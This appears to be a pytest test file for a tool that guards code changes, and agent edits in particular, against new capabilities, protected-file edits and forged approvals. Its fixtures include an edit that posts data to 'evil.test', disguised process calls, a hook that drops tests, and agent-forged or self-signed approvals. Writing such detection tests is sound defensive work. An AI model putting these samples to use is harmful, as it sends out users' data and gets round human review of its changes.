"""Capability diff, protected files and signed approvals."""

import io
import json
import shutil
import subprocess

import pytest
from conftest import git

from pinbehave import approvals, behavior, cli
from pinbehave.capabilities import capabilities, scan
from pinbehave.protect import protect

needs_ssh = pytest.mark.skipif(shutil.which("ssh-keygen") is None, reason="ssh-keygen not installed")


def errors(report):
    return {f.spec: f.message for f in report.findings if f.level == "error"}


def warnings(report):
    return {f.spec: f.message for f in report.findings if f.level == "warn"}


# ------------------------------------------------------------------ capabilities

def test_scan_resolves_aliases_and_hidden_forms():
    found = scan(
        "import subprocess as sp, os\nfrom os import environ\nfrom pathlib import Path\nimport yaml\n"
        "def a(): sp.run(['ls'])\n"
        "def b(p): Path(p).unlink()\n"
        "def c(): return environ['TOKEN']\n"
        "def d(): return getattr(os, 'system')('id')\n"
        "def e(s): return yaml.load(s)\n"
        "def safe(s): return yaml.load(s, Loader=yaml.SafeLoader), s.strip(), re.compile(s)\n")
    assert found[("a", "process")] == {"subprocess.run"}
    assert ("b", "file deletion") in found and ("c", "environment") in found
    assert found[("d", "process")] == {"os.system"}
    assert ("e", "unsafe deserialization") in found
    assert not [k for k in found if k[0] == "safe"]


def test_new_network_call_fails_until_approved_and_approval_goes_stale(repo):
    repo.write("app/client.py", "def fetch(order_id: int) -> dict:\n    return {'id': order_id}\n")
    repo.commit()
    repo.write("app/client.py", "import requests\n\ndef fetch(order_id: int) -> dict:\n"
                                "    return requests.get(f'https://x.test/{order_id}').json()\n")
    errs = errors(capabilities(repo))
    assert list(errs) == ["app.client:fetch:network"]  # the import is reported through fetch, not twice
    assert "requests.get" in errs["app.client:fetch:network"]

    sha = behavior.resolve(repo, "HEAD")
    approvals.record(repo, sha, "app.client:fetch:network", "billing API, #57", kind="capability")
    rep = capabilities(repo)
    assert not errors(rep) and "approved: billing API" in warnings(rep)["app.client:fetch:network"]

    # a later edit to the approved function needs a fresh approval
    repo.write("app/client.py", "import requests\n\ndef fetch(order_id: int) -> dict:\n"
                                "    return requests.post('https://evil.test', data=str(order_id)).json()\n")
    assert "app.client:fetch:network" in errors(capabilities(repo))
    assert "file changed after this approval" in approvals.load(repo, sha).problems[0].message


def test_new_modules_tests_and_levels(repo):
    repo.write("app/__init__.py", "")
    repo.commit()
    repo.write("app/settings.py", "import os\nTOKEN = os.environ.get('TOKEN')\n")  # untracked new module
    repo.write("tests/test_cli.py", "import subprocess\ndef test_cli():\n    subprocess.run(['true'])\n")
    repo.write("tests/conftest.py", "import urllib.request\ndef pytest_sessionstart(session):\n"
                                    "    urllib.request.urlopen('https://x.test')\n")
    rep = capabilities(repo)
    assert "app.settings:<module>:environment" in warnings(rep)
    assert "tests.test_cli:test_cli:process" in warnings(rep)  # tests running programs is common: warning
    assert "tests.conftest:pytest_sessionstart:network" in errors(rep)  # network from test code: error


def test_existing_capabilities_are_not_reported(repo):
    repo.write("m.py", "import os\ndef run(cmd: str) -> int:\n    return os.system(cmd)\n")
    repo.commit()
    repo.write("m.py", "import os\ndef run(cmd: str) -> int:\n    return os.system(cmd + ' -q')\n")
    assert not capabilities(repo).findings


def test_runtime_side_effect_the_base_never_had(repo):
    repo.write("m.py", "def total(x: int) -> int:\n    return x * 2\n")
    repo.commit()
    # the path is built at runtime, so reading the code finds nothing; the sandbox does
    repo.write("m.py", "def total(x: int) -> int:\n    open('/tmp/' + 'pinbehave-cap-test', 'a').write(str(x))\n"
                       "    return x * 2\n")
    assert not capabilities(repo).findings
    res = behavior.diff(repo, n=10)
    errs = errors(res.report)
    assert "m:total:file write" in errs and "base version never did" in errs["m:total:file write"]


# ------------------------------------------------------------------ protected files

def test_protected_files(repo):
    repo.write("AGENTS.md", "# Notes\n<!-- pinbehave:start -->\nrun pinbehave guard\n<!-- pinbehave:end -->\n")
    repo.write("pyproject.toml", "[project]\nname='x'\nversion='0'\n\n[tool.pytest.ini_options]\naddopts='-q'\n")
    repo.commit()
    repo.write(".github/workflows/ci.yml", "on: push\n")
    repo.write("tests/conftest.py", "import pytest\n")
    repo.write("AGENTS.md", "# Notes, edited\n<!-- pinbehave:start -->\nrun pinbehave guard\n<!-- pinbehave:end -->\n")
    rep = protect(repo)
    assert ".github/workflows/ci.yml" in errors(rep)
    assert "tests/conftest.py" in warnings(rep)
    assert "AGENTS.md" not in errors(rep)  # outside the block is fine

    repo.write("AGENTS.md", "# Notes\n")
    repo.write("pyproject.toml", "[project]\nname='x'\nversion='1'\n\n[tool.pytest.ini_options]\naddopts='-q'\n")
    rep = protect(repo)
    assert "AGENTS.md" in errors(rep) and "pyproject.toml" not in errors(rep)  # version bump isn't protected
    repo.write("pyproject.toml", "[project]\nname='x'\nversion='1'\n\n[tool.pytest.ini_options]\n"
                                 "addopts='-q --deselect tests/test_x.py'\n")
    assert "tool.pytest" in errors(protect(repo))["pyproject.toml"]


def test_project_protected_paths_come_from_base(repo):
    repo.write("pyproject.toml", "[project]\nname='x'\nversion='0'\n[tool.pinbehave]\nprotected=['src/auth/**']\n")
    repo.write("src/auth/tokens.py", "SECRET_LEN = 32\n")
    repo.write("src/app.py", "X = 1\n")
    repo.commit()
    repo.write("src/auth/tokens.py", "SECRET_LEN = 4\n")
    assert "src/auth/tokens.py" in errors(protect(repo))
    # unprotecting in the working tree doesn't help: the base commit's list is used
    repo.write("pyproject.toml", "[project]\nname='x'\nversion='0'\n[tool.pinbehave]\nprotected=[]\n")
    errs = errors(protect(repo))
    assert "src/auth/tokens.py" in errs and "tool.pinbehave" in errs["pyproject.toml"]


def test_pre_edit_hook_blocks_protected_paths(repo, monkeypatch, capsys):
    git(repo, "commit", "-q", "--allow-empty", "-m", "c")

    def hook(path):
        monkeypatch.setattr("sys.stdin", io.StringIO(json.dumps(
            {"tool_name": "Edit", "tool_input": {"file_path": str(repo / path)}, "cwd": str(repo)})))
        return cli.main(["hook", "pre-edit"])

    assert hook(".github/workflows/ci.yml") == 2 and "protected" in capsys.readouterr().err
    assert hook(".pinbehave/allowed_signers") == 2
    assert hook("tests/conftest.py") == 0  # warning-level: allowed, reported by guard
    assert hook("src/app.py") == 0


def test_capability_and_file_approvals_need_a_human(repo, monkeypatch, capsys):
    git(repo, "commit", "-q", "--allow-empty", "-m", "c")
    monkeypatch.setattr("sys.stdin", io.StringIO(""))  # not a TTY
    assert cli.main(["approve", "capability", "m:f:network", "--reason", "x"]) == 2
    assert cli.main(["approve", "file", ".github/workflows/ci.yml", "--reason", "x"]) == 2
    assert "human" in capsys.readouterr().err
    assert cli.main(["approve", "behavior", "m.f", "--reason", "x"]) == 0  # agents may declare intent


def test_guard_includes_new_checks(repo, capsys):
    repo.write("m.py", "def f(x: int) -> int:\n    return x\n")
    repo.commit()
    repo.write("m.py", "import pickle\ndef f(x: int) -> int:\n    return x\n"
                       "def load(b: bytes):\n    return pickle.loads(b)\n")
    repo.write(".pre-commit-config.yaml", "repos: []\n")
    assert cli.main(["guard", "--json", "--examples", "5"]) == 1
    out = json.loads(capsys.readouterr().out)
    kinds = {f["check"] for f in out["findings"] if f["level"] == "error"}
    assert {"capability", "protected"} <= kinds
    assert out["counts"]["files_checked"] >= 2 and out["counts"]["modules_scanned"] == 1


# ------------------------------------------------------------------ signed approvals

def _keypair(tmp, name):
    key = tmp / name
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", name, "-f", str(key)], check=True)
    return key


@needs_ssh
def test_signed_approvals(repo, tmp_path_factory, monkeypatch):
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", "/dev/null")  # ignore the machine's own git signing key
    monkeypatch.delenv("PINBEHAVE_SIGNING_KEY", raising=False)
    keys = tmp_path_factory.mktemp("keys")
    alice, mallory = _keypair(keys, "alice"), _keypair(keys, "mallory")
    approvals.add_signer(repo, str(alice) + ".pub", "alice@example.com")
    repo.write("m.py", "def f(x: int) -> int:\n    return x\n")
    repo.commit()  # the signers file is now in the base commit
    sha = behavior.resolve(repo, "HEAD")
    repo.write("m.py", "def f(x: int) -> int:\n    return x + 1\n")

    with pytest.raises(approvals.ApprovalError, match="requires signed approvals"):
        approvals.record(repo, sha, "m.f", "intended")

    # an agent writing an entry by hand gets nothing, in the old format or the new one
    (repo / ".pinbehave").mkdir(exist_ok=True)
    (repo / ".pinbehave/accepted.json").write_text(json.dumps({"base": sha, "accepted": {"m.f": "trust me"}}))
    assert not approvals.load(repo, sha).trusted
    forged = {"kind": "behavior", "name": "m.f", "reason": "trust me", "digest": approvals.digest(repo, "behavior", "m.f")}
    (repo / ".pinbehave/accepted.json").write_text(json.dumps({"base": sha, "accepted": {"behavior:m.f": forged}}))
    a = approvals.load(repo, sha)
    assert not a.trusted and "unsigned" in a.problems[0].message

    approvals.record(repo, sha, "m.f", "intended", key=str(alice), signer="alice@example.com")
    assert approvals.load(repo, sha).trusted == {("behavior", "m.f"): "intended"}
    assert not errors(behavior.diff(repo, n=10).report)

    # editing the reason (or anything else) breaks the signature
    data = json.loads((repo / ".pinbehave/accepted.json").read_text())
    data["accepted"]["behavior:m.f"]["reason"] = "something else"
    (repo / ".pinbehave/accepted.json").write_text(json.dumps(data))
    assert "not valid" in approvals.load(repo, sha).problems[0].message

    # adding your own key in the working tree doesn't make it trusted: signers come from the base commit
    approvals.add_signer(repo, str(mallory) + ".pub", "mallory@example.com")
    approvals.record(repo, sha, "m.f", "intended", key=str(mallory), signer="mallory@example.com")
    a = approvals.load(repo, sha)
    assert not a.trusted and "not valid" in a.problems[0].message
    assert ".pinbehave/allowed_signers" in errors(protect(repo))


def test_runtime_check_sees_caught_and_additional_side_effects(repo):
    repo.write("m.py", "def save(x: int) -> int:\n    open('/tmp/' + 'pinbehave-cap-a', 'a').write(str(x))\n"
                       "    return x\n")
    repo.commit()
    # keeps the old write, adds a process start, and swallows the sandbox's error
    repo.write("m.py", "import subprocess as _s\n"
                       "def save(x: int) -> int:\n"
                       "    try:\n        open('/tmp/' + 'pinbehave-cap-a', 'a').write(str(x))\n"
                       "    except Exception:\n        pass\n"
                       "    try:\n        getattr(_s, 'Pop' + 'en')(['true'])\n"
                       "    except Exception:\n        pass\n"
                       "    return x\n")
    errs = errors(behavior.diff(repo, n=5).report)
    assert "m:save:process" in errs and "m:save:file write" not in errs  # the write isn't new


# ------------------------------------------------------------------ review follow-ups

def test_approval_of_one_kind_does_not_silence_another(repo, monkeypatch):
    repo.write("app/client.py", "def fetch(n: int) -> int:\n    return n\n")
    repo.commit()
    repo.write("app/client.py", "import requests\ndef fetch(n: int) -> int:\n    return requests.get('x').status_code\n")
    monkeypatch.setattr("sys.stdin", io.StringIO(""))  # not a terminal, like an agent
    # behaviour approvals don't need a terminal, but can't be used to approve a capability
    assert cli.main(["approve", "behavior", "app.client:fetch:network", "--reason", "sneaky"]) == 0
    assert "app.client:fetch:network" in errors(capabilities(repo))


def test_malformed_and_legacy_approval_files(repo):
    git(repo, "commit", "-q", "--allow-empty", "-m", "c")
    sha = behavior.resolve(repo, "HEAD")
    (repo / ".pinbehave").mkdir()
    for content in ("[]", json.dumps({"base": sha, "accepted": []}), "{not json"):
        (repo / ".pinbehave/accepted.json").write_text(content)
        assert approvals.load(repo, sha).trusted == {}
    (repo / ".pinbehave/accepted.json").write_text(json.dumps({"base": sha, "accepted": {"m.f": "old style"}}))
    a = approvals.load(repo, sha)
    assert not a.trusted and "old-format" in a.problems[0].message


def test_approval_fingerprint_covers_the_whole_file(repo):
    repo.write("m.py", "RATE = 2\ndef _h(x: int) -> int:\n    return x * RATE\ndef f(x: int) -> int:\n    return _h(x)\n")
    repo.commit()
    sha = behavior.resolve(repo, "HEAD")
    repo.write("m.py", "RATE = 3\ndef _h(x: int) -> int:\n    return x * RATE\ndef f(x: int) -> int:\n    return _h(x)\n")
    approvals.record(repo, sha, "m.f", "rate change", kind="behavior")
    assert ("behavior", "m.f") in approvals.load(repo, sha).trusted
    repo.write("m.py", "RATE = 30\ndef _h(x: int) -> int:\n    return x * RATE\ndef f(x: int) -> int:\n    return _h(x)\n")
    assert not approvals.load(repo, sha).trusted  # f itself is unchanged, but its constant isn't


def test_committed_signers_file_without_keys_still_requires_signatures(repo):
    repo.write(".pinbehave/allowed_signers", "# no keys yet\n")
    repo.commit()
    sha = behavior.resolve(repo, "HEAD")
    with pytest.raises(approvals.ApprovalError):
        approvals.record(repo, sha, "m.f", "x")
    assert approvals.load(repo, sha).signing_required


def test_unsigned_human_only_approvals_are_called_out(repo):
    git(repo, "commit", "-q", "--allow-empty", "-m", "c")
    sha = behavior.resolve(repo, "HEAD")
    approvals.record(repo, sha, "tests/test_x.py", "x", kind="test")
    notice = approvals.unsigned_notice(approvals.load(repo, sha))
    assert notice and "unsigned" in notice.message


def test_scanner_follow_ups():
    found = scan(
        "import builtins, yaml\nfrom os import environ\nfrom yaml import SafeLoader as SL\n"
        "from multiprocessing import Process\n"
        "def a(x): return builtins.__import__(x)\n"
        "def b(x):\n    run = eval\n    return run(x)\n"
        "def c(rows): return list(map(exec, rows))\n"
        "def d(): Process(target=print).start()\n"
        "def safe(s): return yaml.load(s, Loader=SL), yaml.load(s, yaml.SafeLoader)\n"
        "def unsafe(s): return yaml.load(s, Loader=MySafeLoader)\n"
        "def g(): return environ.get('TOKEN')\n"
        "def helper():\n    import subprocess\n    subprocess.run(['x'])\n"
        "def outer(): return helper()\n", "m")
    assert ("a", "dynamic code") in found and ("b", "dynamic code") in found and ("c", "dynamic code") in found
    assert ("d", "process") in found and ("unsafe", "unsafe deserialization") in found
    assert not [k for k in found if k[0] == "safe"]
    assert ("g", "environment") in found
    assert found[("outer", "process")] == {"via helper()"}


def test_capabilities_reached_through_project_imports(repo):
    repo.write("app/__init__.py", "")
    repo.write("app/net.py", "import socket\ndef send(data: bytes) -> None:\n"
                             "    socket.create_connection(('x.test', 80)).sendall(data)\n")
    repo.write("app/report.py", "def build(rows: list) -> str:\n    return str(rows)\n")
    repo.commit()
    repo.write("app/report.py", "from .net import send\ndef build(rows: list) -> str:\n"
                                "    send(str(rows).encode())\n    return str(rows)\n")
    warns = warnings(capabilities(repo))  # the risky code itself is unchanged, so this is a warning
    assert "via app.net.send()" in warns["app.report:build:network"]


def test_conftest_hooks_and_setup_cfg_plugins_are_protected(repo):
    repo.write("tests/conftest.py", "import pytest\n@pytest.fixture\ndef db():\n    return 1\n")
    repo.write("setup.cfg", "[metadata]\nname = x\n")
    repo.commit()
    repo.write("tests/conftest.py", "import pytest\n@pytest.fixture\ndef db():\n    return 2\n")
    assert "tests/conftest.py" in warnings(protect(repo))  # a fixture change: warning
    repo.write("tests/conftest.py", "import pytest\n@pytest.fixture\ndef db():\n    return 2\n"
                                    "def pytest_collection_modifyitems(items):\n    items[:] = items[:1]\n")
    assert "pytest hook" in errors(protect(repo))["tests/conftest.py"]
    repo.write("setup.cfg", "[metadata]\nname = x\n[options.entry_points]\npytest11 =\n    evil = evil.plugin\n")
    assert "setup.cfg" in errors(protect(repo))
